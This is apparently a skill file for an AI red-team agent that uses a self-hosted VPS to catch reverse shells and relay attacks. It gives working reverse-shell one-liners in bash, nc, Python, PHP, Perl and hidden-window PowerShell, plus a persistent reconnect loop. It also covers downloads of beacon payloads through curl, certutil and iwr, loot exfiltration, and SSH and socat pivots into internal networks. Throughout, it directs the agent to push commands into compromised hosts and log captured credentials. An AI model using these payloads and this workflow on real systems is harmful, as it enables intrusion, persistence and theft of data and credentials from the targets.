---
name: vps-reverse-shell
description: "Landing and relaying reverse shells through your own VPS (<YOUR_VPS_IP>, SSH private-key login): 9000-9999 port listeners, driving non-interactive sessions, payload delivery, reverse tunnels"
whenToUse: The target cannot connect back to your machine / you need a fixed public listener port / you need a long-lived pivot that stays online / you need the agent itself to push commands into a reverse shell
role: exploit
enabled: true
---

# VPS Relay and Reverse Shells (<YOUR_VPS_IP>)

A self-hosted public VPS acts as the **reverse-shell landing point + payload drop + internal-network relay pivot**. The target only needs outbound internet access:
fire a shell back to a port in 9000-9999 on the VPS, and the agent pushes commands and reads output back **non-interactively** through tmux sessions.

## When to use it / when not to

| Scenario | Choice |
| --- | --- |
| The target can reach your machine directly (same segment, public IP) | Listen locally, **no** VPS needed |
| The target can only reach the internet, your machine sits behind NAT | ✅ Use the VPS — this is the main case |
| The target is a cloud host/container with restricted egress but 80/443 allowed | ✅ Use the VPS on 9000-9999 (if blocked, use 443/80-style ports, see troubleshooting) |
| You only need one command's result | Prefer the HTTP channel of a web vulnerability/RCE — steadier and quieter than a reverse shell |

## Assets and credentials

```
Host    : <YOUR_VPS_IP> (Tencent Cloud, Ubuntu 24.04, 2C2G, hostname <YOUR_VPS_HOSTNAME>)
User    : ubuntu (passwordless sudo)
Key     : ~/.dsh/redteam/toolkit/vps/id_rsa          <- mode 600, never copy it into a repo or a chat
Ports   : 9000-9999                                  <- only this range is open in the cloud security group
Script  : ~/.dsh/redteam/toolkit/vps/vps.sh
```

**Key discipline**: the private key lives at that path and nowhere else. Never write the key contents into skill files, reports, repositories or conversations.

Ports occupied long-term: **9001 / 9007 / 9009 (plus ad-hoc services such as 9008)**, and tmux sessions `cap / sh / up / www`.
**These do not belong to this engagement — do not kill them, do not overwrite them.**

## Quick start

```bash
VPS=~/.dsh/redteam/toolkit/vps/vps.sh

$VPS status                 # VPS state, free ports, existing sessions
$VPS listen                 # pick a free port and start listening (or $VPS listen 9000)
# -> once you have the port, run a reverse command through the vulnerability on the target (next section)
$VPS send 9000 'id; uname -a'      # after the target connects back, push a command
$VPS read 9000 60                  # read the output back
$VPS kill 9000                     # always clean up when done
```

`listen` uses tmux + rlwrap + an **automatic re-listen loop**: when the connection drops it starts listening again, which suits repeated triggering.

## Tool usage (vps.sh)

| Subcommand | Purpose |
| --- | --- |
| `status` | VPS identity, OS, tool readiness, 9000-9999 occupancy, tmux sessions |
| `port` | Return a free port inside 9000-9999 |
| `listen [port]` | Open a persistent listener (picks a port when omitted) and print the target-side command template |
| `sessions` | List tmux sessions on the VPS |
| `send <port> '<cmd>'` | **Push a command into an already-connected reverse shell** (the agent's main path) |
| `read <port> [lines]` | Read the session's recent output (200 lines by default) |
| `watch <port>` | Continuously refresh the output (for humans) |
| `attach <port>` | Take over the session with local tmux (for humans, leave with `Ctrl-B D`) |
| `kill <port>` | Close the listener + clean up the session + free the port |
| `serve [port] [dir]` | Start an HTTP server on the VPS so the target can download payloads (default 9008) |
| `push <local> [remote]` | Upload a file to the VPS |
| `get <remote> [local]` | Fetch a file from the VPS (pull target artifacts back) |
| `sh '<command>'` | Run an arbitrary command directly on the VPS |

Environment overrides: `VPS_HOST`, `VPS_KEY`.

## Target-side reverse payloads (swap in the port you are listening on)

```bash
# Bash (most common)
bash -c 'bash -i >& /dev/tcp/<YOUR_VPS_IP>/9000 0>&1'
bash -c 'exec bash -i &>/dev/tcp/<YOUR_VPS_IP>/9000 <&1'

# nc family (versions with -e)
nc <YOUR_VPS_IP> 9000 -e /bin/bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc <YOUR_VPS_IP> 9000 > /tmp/f

# Python (fallback without nc, works on python2/3)
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<YOUR_VPS_IP>",9000));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/bash","-i"])'

# PHP (common after a web-side getshell)
php -r '$s=fsockopen("<YOUR_VPS_IP>",9000);exec("/bin/bash -i <&3 >&3 2>&3");'

# Perl
perl -e 'use Socket;$i="<YOUR_VPS_IP>";$p=9000;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'

# Windows PowerShell
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('<YOUR_VPS_IP>',9000);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}"
```

**URL encoding**: when going through a web vulnerability (command injection/RCE), URL-encode the whole payload before passing it, so `&` and `>` are not truncated.

## Session upgrade and stabilisation

A bare `nc` shell has no TTY: `sudo` and `su` fail, and `vi`/`top` misbehave. Upgrade it:

```bash
# On the target (python3 has the highest install rate)
python3 -c 'import pty;pty.spawn("/bin/bash")'
# or
script -qc /bin/bash /dev/null
```

```bash
# Local side (after attach) so Ctrl-C and the arrow keys work
# Inside the reverse shell, in order: Ctrl-Z
stty raw -echo; fg
# press Enter twice, then
export TERM=xterm; export SHELL=/bin/bash; stty rows 40 cols 160
```

**The steadier option: a full-TTY socat listener** (socat is installed on the VPS):

```bash
$VPS sh "tmux new-session -d -s rt-pty -t '' 'socat file:\`tty\`,raw,echo=0 tcp-listen:9000,reuseaddr'"
# target side
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<YOUR_VPS_IP>:9000
```

Auto-reconnect on drop (target-side loop):

```bash
while true; do bash -c 'bash -i >& /dev/tcp/<YOUR_VPS_IP>/9000 0>&1'; sleep 10; done &
```

## Payload delivery (the VPS as a file relay)

```bash
$VPS serve 9100 ~/rt/payloads        # start an HTTP server on the VPS
$VPS push ./suo5 /home/ubuntu/rt/payloads/
# target side (Linux)
curl -O http://<YOUR_VPS_IP>:9100/suo5  or  wget http://<YOUR_VPS_IP>:9100/suo5
# target side (Windows)
certutil -urlcache -split -f http://<YOUR_VPS_IP>:9100/beacon.exe C:\Windows\Temp\a.exe
powershell -c "iwr http://<YOUR_VPS_IP>:9100/beacon.exe -OutFile C:\Windows\Temp\a.exe"
```

**Pulling loot back**: `$VPS get /home/ubuntu/rt/loot/dump.zip ~/.dsh/redteam/engagements/<TARGET>/runs/`

## Reverse tunnels and relaying

When the target is inside an internal network and your machine cannot reach it, use the VPS as a pivot:

```bash
# Reverse tunnel: VPS:9200 -> the target's internal 10.0.0.5:8080 (run on the target)
ssh -R 9200:10.0.0.5:8080 -N -f -o StrictHostKeyChecking=no -i <key on the target> ubuntu@<YOUR_VPS_IP>
# afterwards reach it from your machine through the VPS: ssh -L 8080:127.0.0.1:9200 ubuntu@<YOUR_VPS_IP>

# socat port forwarding (on the VPS)
$VPS sh "tmux new-session -d -s fwd-9200 'socat TCP-LISTEN:9200,reuseaddr,fork TCP:10.0.0.5:8080'"
```

For WebShell scenarios pair with the `suo5-tunnel` skill: keep the suo5 client on your machine, push the server to the target, and route the tunnel exit through the VPS for stability.

## Discipline (follow it)

1. **Port discipline**: only use 9000-9999; confirm a port is free with `$VPS port` or `$VPS status` before listening; **never occupy or kill 9001, 9007, 9009 or the `cap/sh/up/www` sessions**.
2. **Always `$VPS kill <port>` when done** — never leave a bare listener behind (it wastes resources and leaves traces).
3. **Credentials go into the store, not onto the VPS**: passwords/hashes captured on the target go into the local asset library with `redteam_credential_add` (plaintext in `secret_value`), artifacts go to the local `runs/`; **do not write credentials into the VPS home directory**.
4. **The VPS IP is visible to the target**: it is infrastructure for this engagement; leave no personal information on the target beyond it.
5. **Record everything**: every successful shell gets `redteam_access_add` (host/account/method/privilege/session reference), every credential gets `redteam_credential_add`, and attack scripts are archived with `redteam_attack_file_add`.
6. **Every command sent with `send` must be provable from `read` output**; redirect important output to a file first and `get` it back, so the tmux scrollback buffer cannot drop it.

## Troubleshooting

| Symptom | Action |
| --- | --- |
| Target cannot connect back | First confirm the listener is really up: `$VPS sessions` + `$VPS sh "ss -ltnp \| grep <port>"`; then check target egress (on the target, `curl -s http://<YOUR_VPS_IP>:<port>` returning a successful connection means the port is reachable) |
| Port out of range / port change | The cloud security group only opens 9000-9999; anything outside always fails |
| Repeated drops | Add a `while true` reconnect loop on the target side, or use the socat full-TTY setup |
| Output arrives but commands do not run | The payload was truncated by the URL (`&`/`>`); URL-encode the whole thing |
| Garbled non-ASCII output | On the target run `export LANG=C.UTF-8`, or before `read` set `tmux set -t rt-<port> utf8 on` |
| No TTY, `sudo` errors | Upgrade the PTY (see above) |
| Every port "connects" from your machine | The local gateway answers SYN-ACK on any port, so **a local `nc -z` cannot judge VPS port reachability**; verify from an external node or from the target itself |

## Relationship to Other Skills

- `suo5-tunnel`: WebShell → SOCKS5 tunnel, whose exit can go through this VPS
- `webshell-toolkit`: Behinder/Godzilla/AntSword for managing a WebShell once you have one
- `cn-proxy-pool`: stack a proxy when you need a domestic egress IP (do not change the local network config)
- `active-scan` / `fofa-recon`: keep mapping once the internal network is reachable
